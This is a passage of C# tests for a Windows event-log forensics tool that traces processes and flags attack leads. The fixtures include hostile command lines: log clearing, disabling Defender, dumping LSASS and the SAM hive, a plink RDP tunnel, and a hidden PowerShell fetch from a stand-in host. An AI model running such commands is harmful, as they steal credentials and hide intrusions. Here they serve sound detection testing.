        t.Add(Sysmon(1, "A", 10, T("word"), ("ProcessGuid", G(1)), ("ParentProcessGuid", G(9)), ("Image", "winword.exe"), ("ParentImage", "explorer.exe"), ("LogonId", "0x5a3f1")), Sysmon(1, "A", 20, T("ps"), ("ProcessGuid", G(2)), ("ParentProcessGuid", G(1)), ("Image", "powershell.exe"), ("ParentImage", "winword.exe"), ("ProcessId", "500"), ("LogonId", "0x5a3f1")),
            Sysmon(3, "A", 21, T("net"), ("ProcessGuid", G(2)), ("Image", "powershell.exe")), Sysmon(1, "A", 30, T("upd"), ("ProcessGuid", G(3)), ("ParentProcessGuid", G(2)), ("Image", "update.exe"), ("ParentImage", "powershell.exe")), Sysmon(13, "A", 31, T("run"), ("ProcessGuid", G(3)), ("Image", "update.exe")), Sysmon(1, "B", 31, T("hostB"), ("ProcessGuid", G(4)), ("ParentProcessGuid", G(2))));
        t.Add(Sec(4624, "A", 0, T("on"), ("TargetUserName", "bob"), ("TargetLogonId", "0x5a3f1"))); t.Add(Event("Microsoft-Windows-PowerShell", 4104, "A", 22, T("sb"), ("ScriptBlockText", "iex")).Replace("<EventRecordID>", "<Execution ProcessID='500' ThreadID='1'/><EventRecordID>"));
        var s = Go(t, "net"); Check.Equal("on:St word:St ps:St", Tags(t, s.Before), "before"); Check.Equal("sb:Pr upd:St run:St", Tags(t, s.After), "after"); Check.True(s.NotRecorded.Any(n => n.Contains("DNS lookups")), "unlogged type stated");
        Check.True(Tags(t, Go(t, "upd").Before).Contains("net:St"), "what the parent did first"); Check.Equal("on:St word:St ps:Pr net:St", Tags(t, Go(t, "sb").Before.Where(x => x.Row.Id != 3).Concat(Go(t, "ps").After.Where(x => x.Row.Id == 3))), "script joins its process");
    }
    [Test("Trace: a start recorded in both logs shows once, and a service running a program from the story is a lead")]
    public static void Both()
    {
        using var t = new TempStore(); t.Add(P4688(0, "a4", 100, 80, "cmd.exe", ""), P4688(10, "b4", 200, 100, "up.exe", "cmd.exe")); t.Add(Sysmon(1, "A", 0.1, T("a1"), ("ProcessId", "100"), ("Image", @"C:\W\cmd.exe"), ("ProcessGuid", G(1)), ("LogonId", "0x5a3f1")), Sysmon(1, "A", 10.1, T("b1"), ("ProcessId", "200"), ("Image", @"C:\W\up.exe"), ("ProcessGuid", G(2)), ("ParentProcessGuid", G(1)), ("LogonId", "0x5a3f1")), Event("Service Control Manager", 7045, "A", 60, T("svc"), ("ImagePath", @"""C:\W\up.exe"" -k")));
        Check.Equal("b1:St svc:Le", Tags(t, Go(t, "a1").After), "from Sysmon"); Check.Equal("a4", Go(t, "a4") is var s && s.Before.Count == 0 ? t.Store.Load(s.Seed.Key).Get("Tag") : "", "selected record stays"); Check.True(!Tags(t, s.After).Contains("a1"), "twin folded");
    }
    [Test("Trace: many similar events fold into one line without losing any")]
    public static void Fold()
    {
        using var t = new TempStore(); t.Add([Sysmon(1, "A", 0, T("s"), ("ProcessGuid", G(1)), ("Image", "a.exe")), .. Enumerable.Range(1, 40).Select(i => Sysmon(7, "A", i, T("d"), ("ProcessGuid", G(1)), ("ImageLoaded", $"{i}.dll")))]);
        var s = Go(t, "s"); Check.Equal(1, s.After.Count, "one line"); Check.Equal(40, s.After[0].Folded.Count, "all kept");
    }
    [Test("Trace: events with no time, no computer or no connections explain why the story is empty")]
    public static void Empty()
    {
        using var t = new TempStore(); t.Add(Event("Foo", 1, "", 0, T("nohost"))); t.Add(EventAt("Foo", 1, "A", "junk", "1", T("notime"))); t.Add(Event("Foo", 1, "A", 9, T("alone")));
        Check.True(Go(t, "nohost").NotRecorded[0].Contains("does not name a computer"), "host"); Check.True(Go(t, "notime").NotRecorded[0].Contains("no usable time"), "time"); var s = Go(t, "alone"); Check.True(s.Before.Count + s.After.Count == 0 && s.NotRecorded.Count > 2, "alone");
    }
    [Test("Process tree: Security 4688 records give a tree marked as probable")]
    public static void Tree4688()
    {
        using var t = new TempStore(); t.Add(P4688(0, "a", 100, 80, "cmd.exe", "explorer.exe"), P4688(10, "b", 200, 100, "ps.exe", "cmd.exe"), P4688(20, "c", 300, 200, "who.exe", "ps.exe")); var r = new ProcessTracer(t.Store).TraceSecurity(t.Store.Load(t.Find(new() { Keyword = "ps.exe -x" }).Single().Key))!;
        Check.True(r.Root.Title.EndsWith("explorer.exe") && r.Root.Event is null && r.Root.Children[0].Children[0].IsSelected && r.Root.Children[0].Children[0].Children[0].Title.EndsWith("who.exe") && r.Notes[0].Contains("probable"), "tree");
    }
    [Test("Search: the file filter shows one file, together with other filters, counts and the timeline")]
    public static void OneFile()
    {
        using var t = new TempStore(); t.Add(Sec(4624, "A", 0, T("a1")), Sec(4625, "A", 1, T("a2"))); t.Add(Sec(4624, "A", 2, T("b1"))); var files = t.Store.Evidence().OrderBy(e => e.Events).ToList(); long b = files[0].Id, a = files[1].Id;
        using (var s = t.Store.Search(new() { EvidenceId = a })) Check.True(s.Total == 2 && s.Rows.All(r => r.EvidenceId == a) && s.TypeStats().Count == 2 && s.Timeline().Sum(x => x.Count) == 2 && s.ValueStats("Tag").Distinct == 2, "first file");
        Check.Equal("b1", t.Store.Load(t.Find(new() { EvidenceId = b }).Single().Key).Get("Tag"), "second file"); Check.Equal(1, t.Find(new() { EvidenceId = a, Ids = [4624] }).Count, "with an ID"); Check.Equal(0, t.Find(new() { EvidenceId = b, Keyword = "a1" }).Count, "with a word"); Check.Equal(3, t.Find(new()).Count, "all");
    }
    static ProcessTreeResult TreeFor(TempStore t, string tag, string? role = null) => new ProcessTracer(t.Store).For(t.Store.Load(t.Find(new() { Keyword = tag, Field = "Tag", Mode = MatchMode.Equals })[0].Key), role);
    [Test("Process tree: logs without program starts say that no tree can be made, and why")]
    public static void TreeNoStarts()
    {
        using var t = new TempStore(); t.Add(Sec(4624, "A", 0, T("logon"), ("TargetUserName", "bob")), Sysmon(3, "A", 1, T("net"), ("ProcessGuid", G(1)), ("Image", @"C:\x\a.exe")), P4688(2, "other", 100, 80, "cmd.exe", "explorer.exe").Replace("<Computer>A<", "<Computer>B<"));
        foreach (var tag in new[] { "logon", "net" }) { var r = TreeFor(t, tag); Check.True(r.Trace is null && r.Title == "A process tree cannot be made from these logs" && r.Reason.Contains("4688") && r.Reason.Contains("The logs from A"), tag); }
    }
    [Test("Process tree: an event that names no program says so, and one with no computer or time too")]
    public static void TreeNoProgram()
    {
        using var t = new TempStore(); t.Add(P4688(0, "a", 100, 80, "cmd.exe", "explorer.exe"), Sec(4625, "A", 5, T("fail"), ("ProcessId", "0x0"), ("ProcessName", "-")), Sec(4663, "A", 6, T("lost"), ("ProcessId", "0x999"), ("ProcessName", @"C:\x\gone.exe")), Event("Foo", 1, "", 0, T("nohost")));
        var r = TreeFor(t, "fail"); Check.True(r.Trace is null && r.Title == "No process tree for this event" && r.Reason.Contains("does not say which program") && r.Reason.Contains("Story"), "names none");
        r = TreeFor(t, "lost"); Check.True(r.Trace is null && r.Reason.Contains("gone.exe") && r.Reason.Contains("Its start was not recorded"), r.Reason); Check.True(TreeFor(t, "nohost").Reason.Contains("does not name a computer"), "host");
    }
    [Test("Process tree: a program whose start is missing is shown with a warning, and its children")]
    public static void TreeNoStart()
    {
        using var t = new TempStore(); t.Add(Sysmon(3, "A", 5, T("net"), ("ProcessGuid", G(1)), ("Image", @"C:\x\a.exe")), Sysmon(1, "A", 6, T("kid"), ("ProcessGuid", G(2)), ("ParentProcessGuid", G(1)), ("Image", "b.exe")), Sysmon(3, "A", 7, T("alone"), ("ProcessGuid", G(3)), ("Image", "c.exe")));
        var r = TreeFor(t, "net"); Check.True(r.Trace!.Root.Program == "a.exe" && r.Trace.Root.IsSelected && r.Trace.Root.Children.Single().Program == "b.exe" && r.Title == "The start of a.exe was not recorded" && r.Reason.Contains("are shown"), r.Title + r.Reason);
        r = TreeFor(t, "alone"); Check.True(r.Trace!.Root.Children.Count == 0 && r.Reason.Contains("No program that it started"), "alone"); r = TreeFor(t, "kid"); Check.True(r.Title == "" && r.Reason == "", "a complete tree needs no warning");
    }
    [Test("Process tree: events that give only a process ID lead to the tree of that program, marked as probable")]
    public static void TreeByPid()
    {
        using var t = new TempStore(); t.Add(P4688(0, "a", 100, 80, "cmd.exe", "explorer.exe"), P4688(10, "b", 200, 100, "ps.exe", "cmd.exe"), Sec(4663, "A", 15, T("file"), ("ProcessId", "0xc8"), ("ProcessName", @"C:\W\ps.exe")), Sec(4663, "A", 16, T("reused"), ("ProcessId", "0xc8"), ("ProcessName", @"C:\W\other.exe")));
        var r = TreeFor(t, "file"); Check.True(ProcessTracer.Selected(r.Trace!.Root)!.Program == "ps.exe" && r.Trace.Root.Program == "explorer.exe" && r.Remark.Contains("probable"), "tree"); Check.True(TreeFor(t, "reused") is { Trace: null } x && x.Reason.Contains("reused"), "a reused ID is not followed");
    }
    [Test("Process tree: an event with two programs offers both")]
    public static void TreeTwo()
    {
        using var t = new TempStore(); t.Add(Sysmon(1, "A", 0, ("ProcessGuid", G(1)), ("ParentProcessGuid", G(8)), ("Image", "mimi.exe")), Sysmon(1, "A", 1, ("ProcessGuid", G(2)), ("ParentProcessGuid", G(9)), ("Image", "lsass.exe")), Sysmon(10, "A", 5, T("open"), ("SourceProcessGUID", G(1)), ("TargetProcessGUID", G(2)), ("SourceImage", "mimi.exe"), ("TargetImage", "lsass.exe")));
        var both = ProcessTracer.Choices(t.Store.Load(t.Find(new() { Keyword = "open", Field = "Tag" })[0].Key)); Check.Equal("mimi.exe, which did it; lsass.exe, which had it done to it", string.Join("; ", both.Select(c => c.Text)), "choices");
        Check.Equal("mimi.exe", ProcessTracer.Selected(TreeFor(t, "open").Trace!.Root)!.Program, "default"); Check.Equal("lsass.exe", ProcessTracer.Selected(TreeFor(t, "open", both[1].Role).Trace!.Root)!.Program, "other");
    }
    [Test("Index: a 0.5 index opens in 0.6 and keeps its data")]
    public static void Upgrade() { using var t = new TempStore(); t.Add(Sysmon(1, "A", 0)); t.Store.Dispose(); try { using var p = System.Diagnostics.Process.Start("sqlite3", [Path.Combine(t.Dir, "index.db"), "DROP INDEX events_type"]); p.WaitForExit(); } catch (System.ComponentModel.Win32Exception) { /* no sqlite3 tool here: reopening is still checked */ } t.Reopen(); Check.Equal(1, t.Store.FindByIdentifier(new([], []) { Ids = [1] }).Count, "row"); }
}

public static class CaseTests
{
    static EventDetail D(TempStore t, string kw) => t.Store.Load(t.Find(new() { Keyword = kw })[0].Key);
    static string B64(string s) => Convert.ToBase64String(System.Text.Encoding.Unicode.GetBytes(s));

    [Test("Clue: one user, address, computer or file is followed across computers and log formats")]
    public static void Clue()
    {
        using var t = new TempStore();
        t.Add(Sec(4624, "PC1", 0, ("TargetUserName", "bob"), ("TargetDomainName", "LAB"), ("IpAddress", "::ffff:10.0.0.5"), ("Tag", "one")), Sysmon(1, "PC2", 1, ("User", @"LAB\Bob"), ("Image", @"C:\Temp\up.exe")), Sysmon(3, "PC3", 2, ("SourceIp", "10.0.0.5"), ("Image", @"D:\other\UP.EXE")), Sec(4624, "PC4", 3, ("TargetUserName", "bobby"), ("IpAddress", "10.0.0.50")), Event("Service Control Manager", 7045, "PC5", 4, ("ImagePath", @"""C:\x y\up.exe"" -k")));
        int N(EventDetail d, string field) => t.Find(new() { Clue = CorrelationEngine.ClueFor(d, d.Fields.First(f => f.Name == field)) }).Count;
        var one = D(t, "one"); Check.Equal(2, N(one, "TargetUserName"), "user"); Check.Equal(2, N(one, "IpAddress"), "address"); Check.Equal(1, N(one, "System/Computer"), "computer"); Check.Equal(3, N(D(t, @"C:\Temp\up.exe"), "Image"), "file by name"); Check.Equal(3, N(D(t, "-k"), "ImagePath"), "quoted service path");
        Check.True(CorrelationEngine.Clues(one).Select(c => c.Label).SequenceEqual(["PC1", "bob", "10.0.0.5"]), string.Join("|", CorrelationEngine.Clues(one).Select(c => c.Label)));
        Check.Equal(1, t.Find(new() { Clue = CorrelationEngine.ClueFor(one, one.Fields.First(f => f.Name == "IpAddress")), Ids = [3] }).Count, "combines with filters");
    }
    [Test("Findings: status, note, evidence, affected items and flags are saved and survive removing the file")]
    public static void Findings()
    {
        using var t = new TempStore(); var item = t.Add(Sec(4624, "PC1", 0, ("TargetUserName", "bob"), ("TargetDomainName", "LAB"), ("SubjectUserName", "PC1$"), ("IpAddress", "10.0.0.5")), Sysmon(1, "PC1", 5, ("Image", @"C:\up.exe"), ("User", @"NT AUTHORITY\SYSTEM")));
        var keys = t.Find(new()).Select(r => r.Key).ToList(); long id = t.Store.SaveFinding(0, " Logon ", FindingStatus.Suspected, "check"); t.Store.AddEvidence(id, keys); t.Store.AddEvidence(id, keys); t.Reopen();
        var f = t.Store.Findings().Single(); Check.Equal("Logon", f.Title, "title"); Check.Equal(2, f.Events.Count, "once each"); Check.Equal(@"LAB\bob logged on from 10.0.0.5", f.Events[0].What, "sentence"); Check.Equal(@"Accounts=LAB\bob|Addresses=10.0.0.5|Computers=PC1|Files=C:\up.exe", string.Join("|", f.Affected.Select(a => $"{a.Kind}={a.Value}")), "affected");
        Check.True(t.Store.Flags().Count == 2 && t.Store.Flags().Values.All(v => v == FindingStatus.Suspected), "flags"); long two = t.Store.SaveFinding(0, "B", FindingStatus.Confirmed, ""); t.Store.AddEvidence(two, [keys[0]]); Check.Equal(FindingStatus.Confirmed, t.Store.Flags()[keys[0]], "strongest wins");
        t.Store.RemoveEvidence(item.Id); Check.Equal(2, t.Store.Findings()[0].Events.Count, "kept"); Check.True(t.Store.Resolve(f.Events[0]) is null, "not openable"); t.Store.RemoveFinding(id); Check.Equal(1, t.Store.Findings().Count, "removed"); Check.Throws<ArgumentException>(() => t.Store.SaveFinding(0, " ", FindingStatus.Confirmed, ""), "title needed");
    }
    [Test("Index: bookmarks from an older version become suspected findings, once")]
    public static void Bookmarks()
    {
        using var t = new TempStore(); t.Add(Sysmon(1, "A", 0)); var b = t.Store.AddBookmark(t.Find(new())[0]); t.Store.SaveNote(b.Id, "old note"); t.Store.Dispose();
        try { using var p = System.Diagnostics.Process.Start("sqlite3", [Path.Combine(t.Dir, "index.db"), "DROP TABLE findings; DROP TABLE finding_events; DROP TABLE finding_items; DROP TABLE meta;"]); p.WaitForExit(); } catch (System.ComponentModel.Win32Exception) { t.Reopen(); return; }
        t.Reopen(); t.Reopen(); var f = t.Store.Findings().Single(); Check.True(f.Note == "old note" && f.Status == FindingStatus.Suspected && t.Store.Resolve(f.Events[0]) is not null, "carried over");
    }
    [Test("Summary: separates confirmed, suspected and ruled out, leaves ruled-out items out of scope, and uses UTC")]
    public static void Summary()
    {
        using var t = new TempStore(); t.Add(Sec(4624, "PC1", 0, ("TargetUserName", "bob"), ("IpAddress", "10.0.0.5")), Sec(4624, "PC2", 9, ("TargetUserName", "backup"), ("IpAddress", "10.0.0.9"))); var k = t.Find(new()).ToDictionary(r => r.Computer, r => r.Key);
        long a = t.Store.SaveFinding(0, "Bad logon", FindingStatus.Confirmed, "line1\nline2"), b = t.Store.SaveFinding(0, "Backup", FindingStatus.RuledOut, "normal"); t.Store.AddEvidence(a, [k["PC1"]]); t.Store.AddEvidence(b, [k["PC2"]]);
        TimeText.Zone = TimeZoneInfo.CreateCustomTimeZone("x", TimeSpan.FromHours(-8), "x", "x"); string s; try { s = CaseSummary.Build("Case 7", t.Store.Findings(), t.Store.Evidence(), [("PC1", ["No Sysmon"])], T0); } finally { TimeText.Zone = TimeZoneInfo.Utc; }
        Check.True(s.StartsWith("Case 7\r\nStatus at 2026-12-23 10:00:00 UTC") && s.Contains("- 2026-12-23 10:00:00 UTC  Bad logon\r\n  line1\r\n  line2"), s); Check.True(s.Contains("Accounts: bob\r\nComputers: PC1\r\nAddresses: 10.0.0.5\r\n") && !s.Contains("10.0.0.9"), "scope"); Check.True(s.IndexOf("RULED OUT") > s.IndexOf("Bad logon") && s.Contains("- No Sysmon") && s.Contains("SHA-256 "), "sections");
    }
    [Test("Decoder: encoded PowerShell becomes readable, nested and compressed layers included")]
    public static void Decode()
    {
        Check.Equal("whoami /all", CommandDecoder.Decode($"powershell.exe -nop -w hidden -enc {B64("whoami /all")}").Single(), "enc"); Check.Equal("Get-Date; 1", CommandDecoder.Decode($"pwsh /EncodedCommand \"{B64("Get-Date; 1")}\"").Single(), "long form");
        var nested = CommandDecoder.Decode($"powershell -e {B64($"powershell -ec {B64("Write-Host deep")}")}"); Check.True(nested.Count == 2 && nested[1] == "Write-Host deep", "nested");
        using var m = new MemoryStream(); using (var z = new System.IO.Compression.GZipStream(m, System.IO.Compression.CompressionMode.Compress, true)) z.Write("Write-Host zipped"u8); Check.Equal("Write-Host zipped", CommandDecoder.Decode($"IEX(...FromBase64String('{Convert.ToBase64String(m.ToArray())}')...)").Single(), "gzip");
        foreach (var plain in new[] { "powershell -ExecutionPolicy Bypass -File C:\\scripts\\longfilenamehere.ps1", "tool.exe -e AAAAAAAAAAAAAAAAAAAAAAAA", "", new string('A', 2_000_000), $"powershell -enc {Convert.ToBase64String(Enumerable.Range(0, 60).Select(i => (byte)(i * 37)).ToArray())}" }) Check.Equal(0, CommandDecoder.Decode(plain).Count, "left alone: " + plain[..Math.Min(30, plain.Length)]);
        using var t = new TempStore(); t.Add(Sysmon(1, "A", 0, ("Image", @"C:\p.exe"), ("CommandLine", $"p.exe -enc {B64("whoami /all")}"))); Check.True(Describe.Event(t.Store.Load(t.Find(new())[0].Key)).StartsWith("p.exe started with an encoded command:"), "sentence says so");
    }
    [Test("Time: local display and typed local times convert to UTC, including daylight saving")]
    public static void Local()
    {
        try
        {
            TimeText.Zone = TimeZoneInfo.FindSystemTimeZoneById("America/Los_Angeles"); Check.Equal("2026-12-23 02:00:00.000", TimeText.Display(T0.Ticks), "winter"); Check.Equal("UTC-08:00", TimeText.ZoneName(T0.Ticks), "offset"); Check.Equal("UTC-07:00", TimeText.ZoneName(new DateTime(2026, 7, 1).Ticks), "summer offset");
            Check.Equal(T0.Ticks, TimeText.ParseBound("2026-12-23 02:00")!.Value, "typed"); Check.Throws<FormatException>(() => TimeText.ParseBound("2026-03-08 02:30"), "skipped hour"); Check.Equal("2026-12-23 10:00:00.0000000", TimeText.Format(T0.Ticks), "UTC text unchanged");
        }
        finally { TimeText.Zone = TimeZoneInfo.Utc; }
    }
    [Test("Import: a folder gives every EVTX file inside it")]
    public static void Folder() { using var t = new TempStore(); var d = Directory.CreateDirectory(Path.Combine(t.Dir, "logs", "PC1")).FullName; foreach (var n in new[] { "a.evtx", "B.EVTX", "notes.txt", "c.xml" }) File.WriteAllText(Path.Combine(d, n), n); var r = EvidenceFiles.Expand([Path.Combine(t.Dir, "logs"), Path.Combine(d, "a.evtx"), Path.Combine(d, "c.xml")]); Check.True(r.Select(Path.GetFileName).SequenceEqual(["a.evtx", "B.EVTX", "c.xml"]), string.Join("|", r)); }
}

/// <summary>Leads. All cases are made up.</summary>
public static class LeadTests
{
    const string Scm = "Service Control Manager", Log = "Microsoft-Windows-Eventlog";
    static LeadReport Run(params string[] xml) { using var t = new TempStore(); t.Add(xml); return new LeadEngine(t.Store).Run(); }
    static string Fail(double s, string user, string ip, string host = "A") => Sec(4625, host, s, ("TargetUserName", user), ("TargetDomainName", "LAB"), ("IpAddress", ip));
    static string On(double s, string user, string ip, string host = "A", string type = "3") => Sec(4624, host, s, ("TargetUserName", user), ("TargetDomainName", "LAB"), ("IpAddress", ip), ("LogonType", type), ("TargetLogonId", "0x" + (int)(s + 9000)));
    static string Start(double s, string image, string cmd, string parent = "C:\\Windows\\explorer.exe", string host = "A") => Sysmon(1, host, s, ("Image", image), ("CommandLine", cmd), ("ParentImage", parent));
    static Lead Only(LeadReport r, LeadKind kind) => r.Leads.Single(l => l.Kind == kind);

    [Test("Leads: guessing one account, then getting in, is one lead that points at the logon")]
    public static void Guess()
    {
        var r = Run([.. Enumerable.Range(0, 14).Select(i => Fail(i * 3, "bob", "10.0.0.5")), On(62, "bob", "10.0.0.5", type: "10"), On(63, "amy", "10.0.0.9")]);
        var l = Only(r, LeadKind.Guessing); Check.Equal(false, l.Weaker, "strong"); Check.Equal(15L, l.EventCount, "events"); Check.True(l.Title.Contains("then a success for LAB\\bob"), l.Title); Check.True(l.Why.Any(w => w.Contains("14 failed logons within 39 seconds")), string.Join("|", l.Why));
        Check.Equal(l.Events[^1], l.Main, "main is the logon");
    }
    [Test("Leads: typing mistakes, slow failures and another person's logon are not reported as guessing")]
    public static void Typos()
    {
        Check.Equal(0, Run(Fail(0, "bob", "10.0.0.5"), Fail(4, "bob", "10.0.0.5"), Fail(9, "bob", "10.0.0.5"), On(12, "bob", "10.0.0.5")).Leads.Count, "typos");
        Check.Equal(0, Run([.. Enumerable.Range(0, 20).Select(i => Fail(i * 3600, "bob", "10.0.0.5"))]).Leads.Count, "one an hour");
        var l = Run([.. Enumerable.Range(0, 9).Select(i => Fail(i, "bob", "10.0.0.5")), On(30, "amy", "10.0.0.5"), On(40, "bob", "10.0.0.77")]).Leads.Single(); Check.True(l.Weaker && !l.Title.Contains("success"), l.Title);
    }
    [Test("Leads: one address trying many accounts, also from Kerberos records")]
    public static void Spray()
    {
        var l = Only(Run([.. Enumerable.Range(0, 7).Select(i => Sec(4771, "DC", i, ("TargetUserName", "u" + i), ("IpAddress", "::ffff:10.0.0.8"), ("Status", "0x18"))), Sec(4768, "DC", 9, ("TargetUserName", "ok"), ("IpAddress", "10.0.0.8"), ("Status", "0x0"))]), LeadKind.Guessing);
        Check.Equal("10.0.0.8 tried 7 accounts", l.Title, "title"); Check.Equal(7L, l.EventCount, "a request that worked is not a failure");
    }
    [Test("Leads: Office starting PowerShell, a web server starting cmd, and encoded commands")]
    public static void Programs()
    {
        string enc = Convert.ToBase64String(System.Text.Encoding.Unicode.GetBytes("Get-LocalUser; hostname; whoami"));
        var r = Run(Start(1, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell -w hidden -c x", "C:\\Office\\WINWORD.EXE"), Start(50, "C:\\Windows\\System32\\cmd.exe", "cmd /c whoami", "C:\\inetsrv\\w3wp.exe"),
            Start(90, "C:\\Windows\\System32\\powershell.exe", "powershell -enc " + enc), Start(120, "C:\\Windows\\System32\\cmd.exe", "cmd /c dir"));
        Check.Equal(3, r.Leads.Count, "leads"); Check.True(r.Leads.Any(l => l.Title == "Word started a hidden PowerShell"), "office"); Check.True(r.Leads.Any(l => l.Title.StartsWith("A server program started")), "server");
        Check.True(r.Leads.Any(l => l.Why.Any(w => w.Contains("Get-LocalUser; hostname; whoami"))), "decoded"); Check.True(r.Leads.All(l => !l.Weaker), "strong");
    }
    [Test("Leads: a service, a startup entry and the program they run become one lead")]
    public static void Joined()
    {
        const string exe = "C:\\Users\\bob\\AppData\\Local\\Temp\\update.exe";
        var l = Run(Start(0, exe, exe), Sysmon(13, "A", 60, ("TargetObject", "HKU\\S-1-5\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater"), ("Details", exe)), Event(Scm, 7045, "A", 88, ("ServiceName", "UpdaterSvc"), ("ImagePath", exe + " -svc"))).Leads.Single();
        Check.Equal("New service UpdaterSvc runs from a Temp folder", l.Title, "title"); Check.Equal(3L, l.EventCount, "events"); Check.True(l.Why.Any(w => w.Contains("88 seconds earlier")), string.Join("|", l.Why));
        using var t = new TempStore(); t.Add(Start(0, exe, exe), Start(5, "C:\\Windows\\System32\\svchost.exe", "x"), Event(Scm, 7045, "A", 88, ("ServiceName", "UpdaterSvc"), ("ImagePath", exe + " -svc"))); var j = new LeadEngine(t.Store).Run().Leads.Single();
        Check.True(j.TraceFrom != j.Main && t.Store.Load(j.TraceFrom).Row.Id == 1, "trace starts from the program"); var story = new TraceEngine(t.Store).Trace(t.Store.Load(j.Main)); Check.Equal(1, story.Before.Count(s => s.Link == TraceLink.Lead), "the service finds its program");
    }
    [Test("Leads: ordinary services are listed together as one weaker lead")]
    public static void Ordinary()
    {
        var l = Run([.. Enumerable.Range(0, 5).Select(i => Event(Scm, 7045, "A", i * 30, ("ServiceName", "Printer" + (char)('A' + i)), ("ImagePath", "\"C:\\Program Files\\P\\p.exe\" -k")))]).Leads.Single(); Check.True(l.Weaker, "weaker"); Check.Equal("5 new services", l.Title, "title");
    }
    [Test("Leads: a scheduled task's command is read from its XML")]
    public static void Task()
    {
        var l = Run(Sec(4698, "A", 0, ("TaskName", "\\Upd"), ("TaskContent", "&lt;Task&gt;&lt;Exec&gt;&lt;Command&gt;powershell.exe&lt;/Command&gt;&lt;Arguments&gt;-w hidden iwr http://x.example&lt;/Arguments&gt;&lt;/Exec&gt;&lt;/Task&gt;"))).Leads.Single(); Check.Equal("New scheduled task Upd runs PowerShell", l.Title, "title"); Check.Equal(false, l.Weaker, "strong");
    }
    [Test("Leads: a new account made administrator is one lead; Windows' own accounts are not")]
    public static void NewAdmin()
    {
        var l = Run(Sec(4720, "A", 0, ("TargetUserName", "help"), ("TargetDomainName", "A"), ("TargetSid", "S-1-5-21-1-2-3-1005"), ("SubjectUserName", "bob")), Sec(4732, "A", 5, ("TargetUserName", "Administrators"), ("TargetSid", "S-1-5-32-544"), ("MemberSid", "S-1-5-21-1-2-3-1005"), ("SubjectUserName", "bob")),
            Sec(4720, "A", 9, ("TargetUserName", "WDAGUtilityAccount"), ("TargetSid", "S-1-5-21-1-2-3-504")), Sec(4732, "A", 11, ("TargetUserName", "Users"), ("TargetSid", "S-1-5-32-545"), ("MemberSid", "S-1-5-21-1-2-3-1005"))).Leads.Single();
        Check.Equal("New account A\\help was made an administrator", l.Title, "title"); Check.Equal(2L, l.EventCount, "events");
    }
    [Test("Leads: cleared logs, and commands that clear logs or weaken Defender")]
    public static void Hiding()
    {
        var r = Run(Event(Log, 1102, "A", 0, ("SubjectUserName", "bob")), Start(9, "C:\\Windows\\System32\\wevtutil.exe", "wevtutil cl System"), Start(20, "C:\\Windows\\System32\\powershell.exe", "powershell Set-MpPreference -DisableRealtimeMonitoring $true"), Start(30, "C:\\Windows\\System32\\wevtutil.exe", "wevtutil qe System"));
        Check.Equal(3, r.Leads.Count(l => l.Kind == LeadKind.Tracks && !l.Weaker), "leads"); Check.Equal(3, r.Leads.Count, "reading a log is not clearing it");
    }
    [Test("Leads: reading password memory, dumps and password commands; ordinary access is weaker or ignored")]
    public static void Secrets()
    {
        string Open(string image, string access, double s = 0) => Sysmon(10, "A", s, ("SourceImage", image), ("TargetImage", @"C:\Windows\system32\lsass.exe"), ("GrantedAccess", access)); Lead One(params string[] x) => Only(Run(x), LeadKind.Secrets); int None(params string[] x) => Run(x).Leads.Count(l => l.Kind == LeadKind.Secrets);
        Check.True(!One(Open(@"C:\Users\bob\Desktop\mimikatz.exe", "0x1010")).Weaker && !One(Open(@"C:\Users\bob\pd.exe", "0x1fffff")).Weaker && !One(Open(@"C:\Windows\system32\taskmgr.exe", "0x1fffff")).Weaker && !One(Open(@"C:\Windows\System32\rundll32.exe", "0x1010")).Weaker, "strong");
        Check.True(One(Open(@"C:\Users\bob\AppData\Local\Temp\Update.exe", "0x1410")).Weaker, "an updater is weaker"); Check.Equal(0, None(Open(@"C:\Users\bob\x.exe", "0x1400"), Open(@"C:\Windows\system32\csrss.exe", "0x1fffff"), Open(@"C:\Windows\system32\taskmgr.exe", "0x1410"), Open(@"C:\x.exe", "junk")), "ignored");
        Check.Equal(3L, One(Open(@"C:\t\procdump.exe", "0x1fffff"), Sysmon(11, "A", 1, ("TargetFilename", @"C:\t\lsass.dmp"), ("Image", @"C:\t\procdump.exe")), Start(2, @"C:\Windows\System32\reg.exe", @"reg save HKLM\SAM c:\t\s")).EventCount, "one lead"); Check.Equal(0, None(Start(2, @"C:\Windows\System32\reg.exe", @"reg query HKLM\SYSTEM\Setup")), "reading the registry");
    }
    [Test("Leads: a tunnel for Remote Desktop, but not plain SSH or ordinary Remote Desktop")]
    public static void Tunnel()
    {
        var l = Only(Run(Start(0, @"C:\t\plink.exe", "plink.exe 10.0.2.18 -P 80 -C -R 127.0.0.3:4444:127.0.0.2:3389 -l u"), On(30, "bob", "127.0.0.1", type: "10")), LeadKind.Tunnel); Check.True(!l.Weaker && l.EventCount == 2 && l.Title.Contains("Remote Desktop"), l.Title);
        Check.True(Only(Run(On(0, "bob", "127.0.0.1", type: "10")), LeadKind.Tunnel).Title.Contains("from the computer itself"), "logon alone"); Check.True(Only(Run(Start(0, @"C:\t\plink.exe", "")), LeadKind.Tunnel).Weaker, "the tool alone is weaker");
        Check.True(!Only(Run(Sysmon(3, "A", 0, ("Image", @"C:\t\x.exe"), ("SourceIp", "127.0.0.1"), ("DestinationIp", "127.0.0.2"), ("DestinationPort", "3389"))), LeadKind.Tunnel).Weaker, "connection");
        Check.Equal(0, Run(Start(0, @"C:\Windows\System32\OpenSSH\ssh.exe", "ssh bob@server -p 22"), On(1, "bob", "10.0.0.5", type: "10"), On(2, "bob", "127.0.0.1")).Leads.Count(x => x.Kind == LeadKind.Tunnel), "ordinary");
    }
    [Test("Leads: a Windows tool under another name, but not under its own")]
    public static void Renamed()
    {
        static string As(string image, string original, string about) => Sysmon(1, "A", 0, ("Image", image), ("CommandLine", image), ("ParentImage", @"C:\Windows\explorer.exe"), ("OriginalFileName", original), ("Description", about));
        var l = Run(As(@"C:\Tools\svc.exe", "Cmd.Exe", "Windows Command Processor")).Leads.Single(); Check.True(!l.Weaker && l.Title == "svc.exe is the command prompt under another name" && l.Why[0].Contains("original name Cmd.Exe"), l.Title);
        Check.True(Run(As(@"C:\Tools\a.exe", "", "Command-line SSH, Telnet, and Rlogin client")).Leads.Any(x => x.Title.Contains("plink")), "older logs only have the description");
        var o = Run(As(@"C:\osk.exe", "-", "Windows Command Processor")).Leads.Single(); Check.True(o.Title == "osk.exe was replaced with the command prompt" && o.Why.Count == 2, o.Title);
